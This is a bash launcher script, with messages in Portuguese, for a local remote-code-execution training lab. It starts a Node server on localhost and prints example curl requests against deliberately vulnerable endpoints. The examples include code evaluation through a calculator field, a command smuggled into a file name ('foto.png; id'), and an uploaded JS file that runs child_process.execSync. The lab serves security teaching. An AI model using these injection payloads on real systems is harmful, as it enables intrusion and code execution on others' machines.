#!/usr/bin/env bash
source "$(dirname "$0")/../lib/common.sh"

if ! need node; then
  echo "Node não encontrado. Instale Node para rodar o lab local."
  exit 1
fi

cat <<'TXT'
Lab local de RCE em http://127.0.0.1:3000
Só localhost. Ctrl+C para parar.

Em outro terminal, exemplos:
curl -s http://127.0.0.1:3000/
curl -s -X POST http://127.0.0.1:3000/vuln/calc -H 'Content-Type: application/json' -d '{"conta":"2+2"}'
curl -s -X POST http://127.0.0.1:3000/vuln/calc -H 'Content-Type: application/json' -d '{"conta":"process.version"}'
curl -s -X POST http://127.0.0.1:3000/vuln/convert -H 'Content-Type: application/json' -d '{"arquivo":"foto.png; id"}'

Upload:
cat > /tmp/foto.js <<'JS'
module.exports = require("child_process").execSync("id").toString();
JS
curl -s -X POST 'http://127.0.0.1:3000/vuln/upload?nome=foto.js' --data-binary @/tmp/foto.js
curl -s 'http://127.0.0.1:3000/vuln/run?arquivo=foto.js'
curl -s -X POST 'http://127.0.0.1:3000/safe/upload?nome=foto.js' --data-binary @/tmp/foto.js
TXT

cd "$ROOT/lab" || exit 1
node server.js
